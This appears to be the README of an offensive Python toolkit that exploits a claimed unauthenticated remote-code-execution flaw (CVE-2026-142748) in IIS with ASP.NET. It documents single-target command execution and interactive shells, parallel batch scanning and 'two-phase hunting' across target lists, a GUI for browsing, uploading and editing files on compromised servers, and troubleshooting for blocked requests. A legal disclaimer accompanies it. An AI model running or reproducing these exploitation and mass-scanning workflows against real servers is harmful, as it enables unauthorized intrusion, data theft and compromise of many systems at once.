# IIS-Scanner Toolkit — CVE-2026-142748

> **IIS + ASP.NET Framework Unauthenticated Remote Code Execution — CLI + GUI Toolkit**

---

## ⚠️ DISCLAIMER (read first)

This tool may ONLY be used against systems for which you possess **explicit written authorization** from the system owner. Unauthorized scanning, probing, or attacking is **illegal** and constitutes a criminal offense under the Bangladesh Cyber Security Act 2023, India's IT Act 2000, China's Criminal Law §285/§286, the US CFAA, and equivalent computer-crime laws in most jurisdictions. Full legal responsibility rests solely with the user.

The software is provided "as is" with no warranty whatsoever. By running it, you accept this disclaimer in full.

---

## Table of Contents

1. [Overview](#overview)
2. [File Structure](#file-structure)
3. [Requirements](#requirements)
4. [CLI Tool: iisscan.py](#cli-tool-iisscanpy)
   - [Subcommand Overview](#subcommand-overview)
   - [`check` Subcommand](#check-subcommand)
   - [`exec` Subcommand](#exec-subcommand)
   - [`batch` Subcommand](#batch-subcommand)
   - [Common Options](#common-options)
5. [GUI Tool: iisbrowser.py](#gui-tool-iisbrowserpy)
6. [Techniques](#techniques)
7. [WinSxS Database (winsxs.txt)](#winsxs-database-winsxstxt)
8. [Practical Flows / Examples](#practical-flows--examples)
9. [Troubleshooting](#troubleshooting)
10. [Security & Ethics](#security--ethics)
11. [Quick Reference Card](#quick-reference-card)

---

## Overview

**IIS-Scanner** is a toolkit for the unauthenticated RCE vulnerability CVE-2026-142748 in Microsoft IIS + ASP.NET Framework. It consists of two components:

| Tool | Type | Purpose |
|------|------|---------|
| `iisscan.py` | CLI | Check, command execution, batch scanning |
| `iisbrowser.py` | GUI | File browser + interactive terminal |

### Key Features

- ✅ Unauthenticated (no login required)
- ✅ Uses a WinSxS page (no pre-existing page needed)
- ✅ Cookieless session support
- ✅ Single-target + batch mode (parallel)
- ✅ RCE confirmation (`--verify-rce`) — filters false positives
- ✅ Interactive shell
- ✅ Landing-point caching (fast repeat operations)
- ✅ Proxy + TLS support
- ✅ GUI file browser (upload, edit, rename, delete, preview)
- ✅ GUI interactive terminal (history, autocomplete)

---

## File Structure

```
your-folder/
├── iisscan.py              ← main CLI tool
├── iisbrowser.py           ← GUI tool (requires iisscan.py)
├── winsxs.txt              ← WinSxS candidate list
├── targets.txt             ← (you create this) batch target list
├── .iisscan_cache.json     ← (auto) landing-point cache
└── .iisbrowser_history     ← (auto) GUI terminal history
```

**⚠️ Important:** `iisbrowser.py` and `iisscan.py` must be in the **same folder**.

---

## Requirements

### Python
- **Python 3.7+**
- No third-party libraries required (stdlib only)

### Additional for the GUI tool

```bash
# tkinter (usually bundled with Python)
sudo apt install python3-tk       # Linux (Debian/Ubuntu)
# Windows/macOS — bundled with Python install

# Image preview (optional)
pip install Pillow
```

### Make executable (Linux/macOS)

```bash
chmod +x iisscan.py iisbrowser.py
```

---

## CLI Tool: iisscan.py

### Subcommand Overview

| Subcommand | Purpose | Mode |
|------------|---------|------|
| `check` | Verify vulnerability exists | single target |
| `exec` | Run a command or enter a shell | single target |
| `batch` | Scan many targets in parallel | from file |

---

### `check` Subcommand

Verifies whether the vulnerability exists on the target.

#### Basic Usage

```bash
python iisscan.py check --target http://192.0.2.10
```

#### Success Output

```
[+] VULNERABLE  machine=WEB-SERVER01
```

#### Failure Output

```
[!] Vulnerability not confirmed.
[!] 5 attempts, most common status: 404 (5x)
[!] 404 Not Found — traversal didn't land on a real page. ...
```

#### Verify with Proof

After `check` passes, use `exec` to actually run a command:

```bash
python iisscan.py exec --target http://192.0.2.10 --cmd "whoami"
```

---

### `exec` Subcommand

Two modes — single command and interactive shell.

#### Mode 1: Single Command

```bash
python iisscan.py exec --target http://192.0.2.10 --cmd "whoami /all"
```

Any Windows command passed via `--cmd` is executed on the target and its output is shown.

**Examples:**

```bash
# System info
python iisscan.py exec --target http://TARGET --cmd "systeminfo"

# Network info
python iisscan.py exec --target http://TARGET --cmd "ipconfig /all"

# User list
python iisscan.py exec --target http://TARGET --cmd "net user"

# Directory listing
python iisscan.py exec --target http://TARGET --cmd "dir C:\\inetpub\\wwwroot"

# Who am I
python iisscan.py exec --target http://TARGET --cmd "whoami /priv"

# Environment variables
python iisscan.py exec --target http://TARGET --cmd "set"
```

#### Mode 2: Interactive Shell

```bash
python iisscan.py exec --target http://192.0.2.10 --shell
```

**Available in the shell:**

| Command | Purpose |
|---------|---------|
| any Windows command | runs directly |
| `cd <path>` | change working directory (affects subsequent commands) |
| `cd` (no args) | show current directory |
| `exit` / `quit` | leave the shell |
| `Ctrl+C` | cancel running command |

**Sample session:**

```
iisscan> cd C:\inetpub\wwwroot
iisscan> dir
iisscan> type web.config
iisscan> cd ..
iisscan> cd users
iisscan> exit
```

#### Landing-Point Caching

The first `exec --shell` finds the landing point and saves it in `.iisscan_cache.json`. Subsequent runs start faster. If the cache is stale/wrong, the tool automatically rescans.

---

### `batch` Subcommand

Run checks/exploits across many targets in parallel.

#### Mode 1: Fast Scan (check only)

```bash
python iisscan.py batch \
    --targets-file targets.txt \
    --output vuln.txt \
    --workers 10
```

**What happens:**
- Runs only `check` against each target
- Targets that pass `check` are written to `vuln.txt`
- **Fast, but false positives are possible**

#### Mode 2: With RCE Confirmation (reliable)

```bash
python iisscan.py batch \
    -f targets.txt \
    -o confirmed.txt \
    --verify-rce \
    --suspicious-output suspicious.txt \
    --workers 10
```

**What happens:**
- After `check` passes, actually runs an `echo` probe and confirms output returns
- **Only true RCE-confirmed targets** → `confirmed.txt`
- **check passed but exec failed** → `suspicious.txt` (for manual investigation)

#### Output Legend

| Tag | Meaning | Saved to |
|-----|---------|----------|
| `VULN` | check passed (RCE not verified) | `--output` |
| `CONFIRMED` | check + exec — real RCE | `--output` |
| `SUSP` | check passed, exec failed | `--suspicious-output` |
| `clean` | check failed | nowhere |
| `ERROR` | network/system issue | nowhere |

#### Targets File Format

`targets.txt`:
```
# comment lines start with #
http://192.0.2.10
https://192.0.2.11
http://192.0.2.12:8080
http://example.com

# sub-apps
http://192.0.2.20/owa/auth
http://192.0.2.21/sites/team
```

#### Workers Recommendations

| Workers | When to use |
|---------|-------------|
| 3-5 | Internet targets, weak networks |
| 5-10 | general batches, default |
| 10-20 | high-value targets, stable networks |
| 20+ | isolated labs only (triggers a warning) |

---

### Common Options

Available on all subcommands:

#### Technique & Target

| Option | Default | Purpose |
|--------|---------|---------|
| `--technique` | `universal` | `universal` / `page` / `page-cookieless` |
| `--page PATH` | — | existing `.aspx` for the page technique (e.g. `/v.aspx`) |
| `--page-path PATH` | — | relative page path for the universal technique |
| `--base-path PATH` | `/` | application virtual directory |
| `--winsxs DIR` | — | explicitly specify a WinSxS directory (repeatable) |
| `--winsxs-file PATH` | `winsxs.txt` | custom candidate table |

#### Payload Tuning

| Option | Default | Purpose |
|--------|---------|---------|
| `--nonce HEX` | random | 8-character hex nonce |
| `--max-segment N` | 260 | http.sys UrlSegmentMaxLength |
| `--dots N` | 8 | number of `'...'` segments |

#### Network

| Option | Default | Purpose |
|--------|---------|---------|
| `--timeout SEC` | 15 | request timeout |
| `--proxy host:port` | — | HTTP proxy (HTTPS uses CONNECT) |
| `--verify-tls` | OFF | enable TLS certificate verification |

#### Debugging

| Option | Purpose |
|--------|---------|
| `--verbose` | show request/response headers and body |
| `--dry-run` | print request URLs only, don't send |
| `--stop-on-first` | stop after the first failed candidate |

#### Batch-only

| Option | Default | Purpose |
|--------|---------|---------|
| `-f, --targets-file FILE` | (required) | target list |
| `-o, --output FILE` | — | write vulnerable/confirmed URLs here |
| `-w, --workers N` | 5 | parallel threads |
| `--limit N` | — | process only the first N targets |
| `--verify-rce` | OFF | confirm RCE via exec after check |
| `--suspicious-output FILE` | — | check passed but exec failed → here |
| `--read-retries N` | 3 | read-back retries |
| `--read-delay SEC` | 0.5 | delay between retries |

#### Exec-only

| Option | Purpose |
|--------|---------|
| `--cmd "..."` | command to execute |
| `--shell` | interactive shell mode |
| `--read-retries N` | read-back retries (default 3) |
| `--read-delay SEC` | delay between retries (default 0.5s) |

---

## GUI Tool: iisbrowser.py

A graphical file browser + terminal built on top of `iisscan.py`.

### Launch

```bash
python nemesiis_gui.py --target http://192.0.2.10
```

### Screen Layout

```
┌─────────────────────────────┬─────────────────────────┐
│  [←] [→] [↑] [⟳] [pathbar]  │                        │
│  🔍 [search box] [Search]   │                        │
├────────────────────────────┤      Terminal            │
│  📁 Name      Size  Type    │                         │
│  📄 file.txt  1.2K  File    │  iisbrowser> dir         │
│  📁 folder    —     Folder  │  C:\inetpub\wwwroot>     │
│                             │                           │
│  [tabs]  + New tab          │  iisbrowser> whoami       │
│                             │ nt authority\system       │
├─────────────────────────────┤                           │
│  Status bar (full width)    │  iisbrowser> _            │
└─────────────────────────────┴───────────────────────────┘
```

### Feature List

#### File Browser

- ✅ **Multi-tab** — open different folders in different tabs
- ✅ **Recursive search** — via `where /r`
- ✅ **Smart preview**:
  - Text files → syntax-blind viewer
  - Images (jpg/png/gif/webp) → thumbnail via PIL
  - PDF → info dialog + download button
  - Binary (exe/dll/zip) → hexdump (first 4KB)
- ✅ **File operations** (right-click menu):
  - Open / Preview
  - Edit (new editor window)
  - Download
  - Upload here
  - Copy to... / Move to...
  - Rename
  - Delete (with confirmation)
  - New folder...
  - **New file...** — filename + content + save in one dialog
- ✅ **Navigation**: ← → ↑ ⟳, `Backspace` = up

#### Terminal

- ✅ Kali-style (green on black)
- ✅ **Tab autocomplete** (common Windows commands)
- ✅ **Up/Down history** (persistent, `~/.iisbrowser_history`)
- ✅ **Right-click → Copy / Paste / Select All**
- ✅ **Drag to select** text, then right-click → Copy
- ✅ `cd <path>` — change current directory
- ✅ `clear` / `cls` — clear screen
- ✅ `Ctrl+L` — clear
- ✅ `Ctrl+U` — clear input
- ✅ Status indicator (running / ready)

#### Keyboard Shortcuts

| Shortcut | Action |
|----------|--------|
| `F5` | Refresh current folder |
| `Ctrl+F` | Focus search box |
| `Ctrl+L` | Clear terminal |
| `Ctrl+T` | New tab |
| `Ctrl+W` | Close tab |
| `Alt+←` | Back (history) |
| `Alt+→` | Forward |
| `Alt+↑` | Up (parent folder) |
| `Backspace` (in tree) | Up |

### Usage Examples

#### 1. Connect to a target

```bash
python iisbrowser.py --target http://192.0.2.10
```

The script auto-detects:
- the landing point (WinSxS page)
- the start path (`C:\vhosts\domain\httpdocs` or `C:\inetpub\wwwroot`)

#### 2. With a specific start path

```bash
python iisbrowser.py --target http://192.0.2.10 --start-path "C:\\inetpub\\wwwroot"
```

#### 3. Multiple tabs

- Click `+ New tab` → new tab at the same start path
- One tab at `C:\Users`, another at `C:\Windows` — work simultaneously

#### 4. Edit a file

1. Right-click a file in the tree → **Edit**
2. Editor window opens with content
3. Make changes
4. **💾 Save** → uploads in base64 chunks
5. Status bar: `Saved C:\path\file.txt`

#### 5. Create a new file

1. Right-click → **New file...**
2. Dialog: filename + editor
3. **💾 Save**
4. If the file exists → "Overwrite?" prompt
5. All in a single dialog — fast

#### 6. Download

1. Right-click → **Download**
2. Base64 via `certutil -encode`
3. Local save dialog
4. Original bytes saved (UTF-8 safe)

---

## Techniques

Three techniques are available — choose based on context:

### `universal` (default)

**What it does:** Uses a built-in `.aspx` page inside a WinSxS directory to inject the VB payload.

**Advantages:**
- No pre-existing `.aspx` page required
- Works on most IIS+ASP.NET targets

**Limitations:**
- WinSxS directory name must match (version-dependent)
- 404 if directory name is wrong

**Usage:**
```bash
python iisscan.py check --target http://TARGET --technique universal
```

### `page`

**What it does:** Injects the payload into an existing VB `.aspx` page on the target.

**Requirements:**
- An `.aspx` page must exist on the target (e.g. `/v.aspx`)
- Physical path must exceed `259` characters

**Usage:**
```bash
python iisscan.py check --target http://TARGET --technique page --page /v.aspx
```

### `page-cookieless` (recommended when page technique is needed)

**What it does:** `page` technique + cookieless session handling (`/(Y(B))/` pattern).

**Advantages:** Works without session state — succeeds on more targets

**Usage:**
```bash
python iisscan.py check --target http://TARGET --technique page-cookieless --page /v.aspx
```

### Which when?

| Situation | Technique |
|-----------|-----------|
| Generic / unknown target | `universal` |
| Known `.aspx` page on target | `page` |
| `.aspx` exists but cookieless session needed | `page-cookieless` |
| WinSxS 404s but `.aspx` exists | `page` / `page-cookieless` |

---

## WinSxS Database (winsxs.txt)

`winsxs.txt` is the candidate list of WinSxS directory names. The `universal` technique tries them one by one.

### Format

```
# comment lines start with #, anywhere on the line
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515   # live
amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f # local
```

**Rules:**
- One directory name per line
- Everything after `#` is ignored (comment)
- Blank lines ignored
- Duplicates ignored

### Order Matters

The tool tries entries in this order:

```
1. live ×3         ← hit on real targets  (most likely)
2. local           ← worked on the dev machine
3. poc VM          ← tested in a VM
4. poc media       ← from installation media, not tested
```

**Most likely entries first** → fast hits.

### Adding New Entries

On the target machine (manually):
```cmd
dir C:\Windows\WinSxS\*aspnet_webadmin*
```

Copy the directory name from the output into `winsxs.txt`:
```
# tested by me
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.XXXXX.XXXX_none_XXXX   # my test
```

Or directly via CLI:
```bash
python iisscan.py check --target http://TARGET \
    --winsxs "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.XXXXX.XXXX_none_XXXX"
```

### Removed Entry

A note is present in the file:
```
Note: The default.aspx in version 4.0.15805.0 is an uncompressed C# page...
```

This version's `default.aspx` is **uncompressed C#** (not VB) → injecting VB payload would fail to compile. Removed from the list.

**Lesson:** directory exists ≠ page usable.

### If the File Is Missing

The tool has a built-in fallback (7 entries). But if `winsxs.txt` exists, it takes precedence.

---

## Practical Flows / Examples

### Flow 1: Single Target — Quick Check

```bash
# step 1: check
python iisscan.py check --target http://192.0.2.10

# step 2: confirm (RCE proof)
python iisscan.py exec --target http://192.0.2.10 --cmd "whoami"

# step 3: interactive shell
python iisscan.py exec --target http://192.0.2.10 --shell

# step 4: GUI (optional)
python iisbrowser.py --target http://192.0.2.10
```

### Flow 2: Large-Scale Two-Phase Hunting

**Phase 1 — fast scan:**

```bash
python iisscan.py batch \
    -f all_targets.txt \
    -o candidates.txt 
```

**Phase 2 — RCE confirmation from candidates.txt:**

```bash
python iisscan.py batch \
    -f candidates.txt \
    -o confirmed.txt \
    --verify-rce \
    --suspicious-output suspicious.txt 
```
**Phase 2/1 — RCE  Attack Faster from candidates.txt:**

```bash
python iisscan.py batch -f candidates.txt -o vuln.txt \
    --probe-timeout 30 --max-probe-failures 3
```

**Phase 3 — work on confirmed.txt via the GUI:**

```bash
# one at a time
while read url; do
    python iisbrowser.py --target "$url"
done < confirmed.txt
```

### Flow 3: Sub-App Target

For sub-apps like OWA / SharePoint:

```bash
python iisscan.py check \
    --target http://192.0.2.10 \
    --base-path /owa/auth
```

### Flow 4: Manually Specify WinSxS

When 404 occurs:

```bash
# on the target machine (manually):
dir C:\Windows\WinSxS\*aspnet_webadmin*

# then supply the exact name:
python iisscan.py check \
    --target http://192.0.2.10 \
    --winsxs "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515"
```

### Flow 5: Dry Run (see request URLs)

```bash
python iisscan.py check --target http://192.0.2.10 --dry-run
```

### Flow 6: Through a Proxy

```bash
python iisscan.py check \
    --target https://192.0.2.10 \
    --proxy 127.0.0.1:8080 \
    --verify-tls
```

### Flow 7: page Technique

```bash
python iisscan.py check \
    --target http://192.0.2.10 \
    --technique page-cookieless \
    --page /v.aspx
```

---

## Troubleshooting

The tool prints diagnostic messages on every failure. Common issues and solutions:

### `400 Bad Request`

**Causes:**
- `targetFramework >= 4.6.2` — legacy path handling disabled
- `maxUrlLength` lowered
- Site is not ASP.NET Framework

**Solution:**
```bash
python iisscan.py check --target http://TARGET --max-segment 200
```

### `404 Not Found`

**Cause:** WinSxS directory name doesn't match

**Solution:**
```bash
# on the target machine (manually):
dir C:\Windows\WinSxS\*aspnet_webadmin*

# then:
python iisscan.py check --target http://TARGET --winsxs "<exact name>"
```

When using the `page` technique, ensure the physical path exceeds 259 characters.

### `500 Internal Server Error`

**Causes:**
- Payload failed to compile/execute
- Target is already patched

**Solution:** use `--verbose` to see the raw response

### `403 Forbidden`

**Cause:** rejected at the IIS layer — `requestFiltering` / WAF rules

### `302 Redirect`

**Causes:**
- Redirect to login page (authentication required)
- Redirect to errorFE.aspx (file not found)

**Solution:** try `--technique page` or `--winsxs`

### `IpRestrictionModule` mentioned

**Cause:** source IP not whitelisted — request never reached ASP.NET

**Solution:** run from an allowed network

### `RequestFilteringModule` mentioned

**Cause:** extension/path blocked by `requestFiltering`

**Solution:** check `fileExtensions`, `hiddenSegments`, `denyUrlSequences`

### Network Errors

| Message | Cause | Solution |
|---------|-------|----------|
| `Could not resolve hostname` | DNS issue | check the hostname |
| `Connection timed out` | firewall / network | check network and port |
| `Connection refused` | port closed | check the port |
| `TLS certificate verification failed` | wrong certificate | drop `--verify-tls` |
| `TLS handshake failed` | old TLS (1.0/1.1) | check OpenSSL config |

### GUI Issues

| Problem | Cause | Solution |
|---------|-------|----------|
| `tkinter not available` | tkinter missing | `sudo apt install python3-tk` |
| Image preview doesn't work | PIL missing | `pip install Pillow` |
| "No usable landing point" | check failed | run `check` from the CLI first |
| GUI freezes | large file loading | wait (async thread) |

### 3 Consecutive Network Failures

If three consecutive candidates fail at the network layer, the tool stops. The target may be unstable or unreachable.

---

## Security & Ethics

### Rules of Use

1. **Authorized targets only** — use without written permission is illegal
2. **Test in a lab/test environment first**
3. **Keep logs** — record what you do
4. **Don't damage data** — collect proof-of-concept only
5. **Report** — disclose vulnerabilities through proper channels

### Legal Notice

- Unauthorized access, data theft, or system damage are **criminal offenses**
- Bangladesh (Cyber Security Act 2023), India (IT Act 2000), China (Criminal Law §285/§286), USA (CFAA) — computer-crime laws exist in all these jurisdictions
- Read the full disclaimer (`--help` also shows it)

### Resource Cleanup

- `--output` / `--suspicious-output` / `targets.txt` — sensitive, store securely
- `.iisscan_cache.json` — contains landing points, delete when done
- `.iisbrowser_history` — command history, delete when done
- The target creates `%TEMP%\so` and `%TEMP%\se` files — clean up
- GUI uploads/edits create `%TEMP%\sv_*.b64`, `up_*.b64`, `dl_*.b64` on the target — all deleted by the tool

### File Permissions

```bash
# Only you should be able to read sensitive files
chmod 600 targets.txt confirmed.txt .iisscan_cache.json
chmod 700 .iisbrowser_history
```

---

## Quick Reference Card

### CLI — All Commands

```bash
# ── check ──────────────────────────────────
python iisscan.py check --target URL

# ── single command ─────────────────────────
python iisscan.py exec --target URL --cmd "whoami"

# ── interactive shell ──────────────────────
python iisscan.py exec --target URL --shell

# ── batch: fast scan ───────────────────────
python iisscan.py batch -f targets.txt -o vuln.txt -w 10

# ── batch: RCE confirm ─────────────────────
python iisscan.py batch -f targets.txt -o confirmed.txt \
    --verify-rce --suspicious-output suspicious.txt -w 10

# ── technique: page ────────────────────────
python iisscan.py check --target URL \
    --technique page --page /v.aspx

# ── technique: page-cookieless ─────────────
python iisscan.py check --target URL \
    --technique page-cookieless --page /v.aspx

# ── manual WinSxS ──────────────────────────
python iisscan.py check --target URL \
    --winsxs "x86_netfx4-aspnet_webadmin_..."

# ── sub-app ────────────────────────────────
python iisscan.py check --target URL --base-path /owa/auth

# ── proxy + TLS ────────────────────────────
python iisscan.py check --target URL \
    --proxy 127.0.0.1:8080 --verify-tls

# ── dry run ────────────────────────────────
python iisscan.py check --target URL --dry-run

# ── verbose ────────────────────────────────
python iisscan.py check --target URL --verbose
```

### GUI — All Commands

```bash
# ── basic ──────────────────────────────────
python iisbrowser.py --target URL

# ── specific start path ────────────────────
python iisbrowser.py --target URL --start-path "C:\\inetpub\\wwwroot"

# ── specific technique ─────────────────────
python iisbrowser.py --target URL --technique page --page /v.aspx

# ── manual WinSxS ──────────────────────────
python iisbrowser.py --target URL --winsxs "x86_..."

# ── proxy + TLS ────────────────────────────
python iisbrowser.py --target URL --proxy 127.0.0.1:8080 --verify-tls
```

### GUI — Keyboard Shortcuts

| Shortcut | Action |
|----------|--------|
| `F5` | Refresh |
| `Ctrl+F` | Search |
| `Ctrl+L` | Clear terminal |
| `Ctrl+T` | New tab |
| `Ctrl+W` | Close tab |
| `Alt+←` | Back |
| `Alt+→` | Forward |
| `Alt+↑` | Up |
| `Backspace` (in tree) | Up |
| `Tab` (in terminal) | Autocomplete |
| `↑` / `↓` (in terminal) | History |

---

## File Format Reference

### targets.txt (input)

```
# comments
http://192.0.2.10
https://192.0.2.11
http://192.0.2.12:8080
http://example.com/owa/auth
```

### vuln.txt / confirmed.txt / suspicious.txt (output)

```
http://192.0.2.10
https://192.0.2.11
http://192.0.2.12:8080
```

One URL per line — `--output` **appends** as targets pass check.

### .iisscan_cache.json (auto)

```json
{
  "http://192.0.2.10|universal": {
    "landing": "Windows/WinSxS/x86_netfx4-aspnet_webadmin_.../default.aspx",
    "timestamp": 1734567890
  }
}
```

Delete to force a rescan.

### .iisbrowser_history (GUI auto)

```
dir
cd C:\inetpub\wwwroot
whoami
type web.config
```

The last 500 commands are kept.

---

## Version

| Tool | Version | CVE |
|------|---------|-----|
| `iisscan.py` | CLI v5 | CVE-2026-142748 |
| `iisbrowser.py` | GUI v5 | CVE-2026-142748 |
| `winsxs.txt` | database v2 | — |

**Target:** Microsoft IIS + ASP.NET Framework
**Language:** Python 3.7+
**License:** MIT

---

## License

MIT License — see the `LICENSE` file for details.

---

*This documentation is for educational and authorized security testing only. Misuse is the sole responsibility of the user.*
